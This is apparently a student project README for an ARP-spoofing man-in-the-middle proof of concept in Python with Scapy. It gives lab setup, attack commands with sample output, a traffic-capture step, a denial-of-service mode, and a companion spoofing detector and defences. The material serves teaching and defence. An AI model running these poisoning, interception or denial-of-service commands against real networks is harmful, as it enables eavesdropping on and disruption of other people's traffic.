# ARP Spoofing — Proof of Concept

**Security Protocols course — Assignment**
**Team 5:** Yahia El Mehdi Mehzoum · Mohamed El Harchali

A minimal, well-commented Proof of Concept that demonstrates an **ARP cache
poisoning / man-in-the-middle (MITM)** attack on a local network, together with
a **passive detector** that catches it. Everything is written in Python with
[Scapy](https://scapy.net/) so the mechanics stay readable instead of hidden
behind a prebuilt tool.

---

## ⚠️ Ethical and legal notice

This project is for **education only**. Run it **exclusively** inside an
**isolated lab of virtual machines you own** (host-only network). Never target
machines, users, or networks without **explicit written authorization**.
Unauthorized interception of traffic is illegal in most countries. The authors
take no responsibility for misuse.

---

## Contents

| File | Purpose |
|------|---------|
| `arp_spoof.py`  | Red-team: poisons the victim and gateway caches, enables IP forwarding, restores on exit. |
| `arp_detect.py` | Blue-team: sniffs ARP, learns IP→MAC bindings, alerts on conflicts (with an active cross-check). |
| `requirements.txt` | Python dependency (`scapy`). |
| `LICENSE` | MIT, education-only clause. |

---

## 1. Lab topology

This PoC was validated with a **two-VM** lab on a VirtualBox **isolated
network** `10.0.0.0/24` (no NAT to the outside). The victim VM plays **both**
the victim and the gateway roles by adding a secondary IP alias, so a single
machine is enough to demonstrate a full bidirectional MITM:

```
                VirtualBox isolated network  10.0.0.0/24
        ┌───────────────────────────┬───────────────────────────┐
        │                           │                           │
┌───────┴─────────────┐     ┌───────┴─────────────────────────┐
│ ATTACKER  "simo"    │     │ VICTIM / MONITOR  "Monitor"     │
│ Kali Linux          │     │ Ubuntu                          │
│ iface  eth1         │     │ iface  enp0s9                   │
│ IP     10.0.0.9     │     │ IP     10.0.0.5  (victim)       │
│ MAC 08:00:27:92:1e:be │   │        10.0.0.1  (gateway alias)│
│ Scapy               │     │ MAC 08:00:27:00:ab:04           │
└─────────────────────┘     └─────────────────────────────────┘
```

> **Why one victim VM holds two IPs.** A classic MITM poisons the *victim* and
> the *gateway* against each other. To reproduce that with only two VMs, we give
> the Monitor host a second address, `10.0.0.1`, which stands in for the gateway:
>
> ```bash
> # On the Monitor (Ubuntu) VM:
> sudo ip addr add 10.0.0.1/24 dev enp0s9
> ```
>
> The attacker then poisons `10.0.0.5` (victim) and `10.0.0.1` (gateway) exactly
> as it would against two separate hosts. A genuine third gateway VM works too —
> just point `-g` at its IP.

**Setup used**

- Hypervisor: VirtualBox, network mode **Internal Network / Host-Only Adapter**
  — traffic never leaves the physical machine.
- Attacker: **Kali Linux** (`simo`), Scapy preinstalled, interface `eth1`,
  `10.0.0.9`, MAC `08:00:27:92:1e:be`.
- Victim/Monitor: **Ubuntu** (`Monitor`), interface `enp0s9`, `10.0.0.5` plus the
  `10.0.0.1` alias, MAC `08:00:27:00:ab:04`.
- Confirm each VM's interface, IP and MAC with `ip a` before you start.

---

## 2. Install

On the **attacker** VM:

```bash
git clone https://github.com/mohammedelharchali/arp-spoofing-poc.git
cd arp-spoofing-poc
python3 -m venv venv && source venv/bin/activate   # optional
pip install -r requirements.txt
```

Find your interface name with `ip a` (it was `eth1` on the attacker and
`enp0s9` on the victim in our lab).

---

## 3. Reproduce the attack

### Step 0 — Prepare the victim and baseline the cache

On the **Monitor (victim)** VM, add the gateway alias and look at the neighbour
table *before* the attack:

```bash
sudo ip addr add 10.0.0.1/24 dev enp0s9   # gateway stand-in
ip neigh show dev enp0s9
# 10.0.0.9 lladdr 08:00:27:92:1e:be STALE   <-- attacker's real MAC
```

### Step 1 — Launch the MITM

On the **attacker (Kali, `simo`)**:

```bash
sudo python3 arp_spoof.py -t 10.0.0.5 -g 10.0.0.1 -i eth1
```

Real output from the lab:

```
[*] Interface      : eth1
[*] Attacker MAC   : 08:00:27:92:1e:be
[*] Resolving real MAC addresses of the two hosts...
[*] Victim  10.0.0.5        -> 08:00:27:00:ab:04
[*] Gateway 10.0.0.1        -> 08:00:27:00:ab:04
[*] IP forwarding already enabled.
[*] Poisoning started. Press Ctrl-C to stop and restore.
[+] Forged ARP replies sent: 76
```

> Both targets resolve to the **same** MAC (`08:00:27:00:ab:04`) because, in the
> two-VM lab, `10.0.0.5` and `10.0.0.1` are two IPs on the one Monitor host.

### Step 2 — Confirm the poisoning

On the **Monitor**, check the neighbour table again:

```bash
ip neigh show dev enp0s9
# 10.0.0.9 lladdr 08:00:27:92:1e:be STALE
```

The clearest proof is the detector (Step 4): while the attack runs, both
`10.0.0.5` and `10.0.0.1` are seen resolving to the attacker's MAC
`08:00:27:92:1e:be` instead of the host's own `08:00:27:00:ab:04`.

### Step 3 — Observe intercepted traffic

On the **attacker**, open Wireshark (or `tcpdump`) on the same interface:

```bash
sudo tcpdump -i eth1 -n host 10.0.0.5 and not arp -w capture.pcap
```

With IP forwarding on, traffic for the poisoned addresses passes through the
attacker and is relayed onward — the signature of a MITM. Save the `.pcap`
as evidence.

### Step 4 — Stop and clean up

Press **Ctrl-C** on the attacker:

```
[*] Ctrl-C caught. Restoring ARP caches...
[*] IP forwarding disabled.
[*] Caches restored. Lab is clean. Bye.
```

### Optional — Denial of Service mode

Run with `--no-forward` to drop the victim's traffic instead of relaying it
(the victim loses connectivity):

```bash
sudo python3 arp_spoof.py -t 10.0.0.5 -g 10.0.0.1 -i eth1 --no-forward
```

---

## 4. Detect the attack (defensive demo)

On the **Monitor** VM, run the detector **before** starting the attack:

```bash
sudo python3 arp_detect.py -i enp0s9
```

Real output from the lab:

```
[*] Monitoring ARP traffic on enp0s9. Ctrl-C to stop.
[*] Learned 10.0.0.5       -> 08:00:27:00:ab:04
[*] Learned 10.0.0.1       -> 08:00:27:00:ab:04
[*] Binding for 10.0.0.1 updated 08:00:27:00:ab:04 -> 08:00:27:92:1e:be
[*] Binding for 10.0.0.5 updated 08:00:27:00:ab:04 -> 08:00:27:92:1e:be
============================================================
[!!] 16:47:35  POSSIBLE ARP SPOOFING DETECTED
     IP address      : 10.0.0.1
     Known MAC       : 08:00:27:92:1e:be
     Conflicting MAC : 08:00:27:00:ab:04
     -> An attacker may be impersonating this host.
============================================================
```

The detector cross-checks each conflict with an active `who-has` probe so that a
genuine DHCP re-assignment is updated quietly instead of being flagged.

> **Note — running the detector on the victim host.** Because the Monitor VM
> *owns* `10.0.0.5` and `10.0.0.1`, Linux does not answer the detector's own
> `who-has` probes for those addresses. The only reply that comes back is the
> attacker's forged one, so the active cross-check treats the attacker's MAC as
> "authoritative" and first logs a quiet *binding update* — and then, when the
> attacker stops and the host re-announces its true MAC, the conflict reopens and
> the **ARP SPOOFING DETECTED** alert fires. Run the detector on an independent
> third host and every conflict is flagged immediately instead. Either way the
> attack is caught; only the order of the log lines differs.

---

## 5. How it works (short version)

ARP (RFC 826) is **stateless and unauthenticated**: a host caches whatever
`is-at` reply it receives, even one it never asked for. `arp_spoof.py` abuses
this by sending forged replies that bind the gateway's IP to the attacker's
MAC (and vice-versa). `arp_detect.py` leans on the one invariant a healthy LAN
keeps — one IP maps to one MAC — and alarms when that breaks.

Real networks defend against this at the switch with **DHCP Snooping + Dynamic
ARP Inspection (DAI)**, plus **static ARP entries** for critical hosts and
encryption (HTTPS/SSH) so that even a successful MITM yields no cleartext. See
the accompanying essay for the full analysis.

---

## 6. Troubleshooting

| Symptom | Fix |
|---------|-----|
| `Could not resolve MAC` | Host is down or on another interface; check `-i` and that all VMs ping each other. |
| Victim loses internet during MITM | IP forwarding not set; the script sets it, but verify `cat /proc/sys/net/ipv4/ip_forward` returns `1`. |
| `Operation not permitted` | Run with `sudo` (raw sockets need root). |
| No alert from detector | Start the detector **before** the attack so it learns the real bindings first. |

---

## 7. References

Full academic references are in the essay. Key ones:

- D. Plummer, *An Ethernet Address Resolution Protocol*, **RFC 826**, 1982.
- S. Cheshire, *IPv4 Address Conflict Detection*, **RFC 5227**, 2008.
- Cisco, *Configuring Dynamic ARP Inspection* (DAI) and DHCP Snooping.
- Scapy documentation — https://scapy.readthedocs.io/
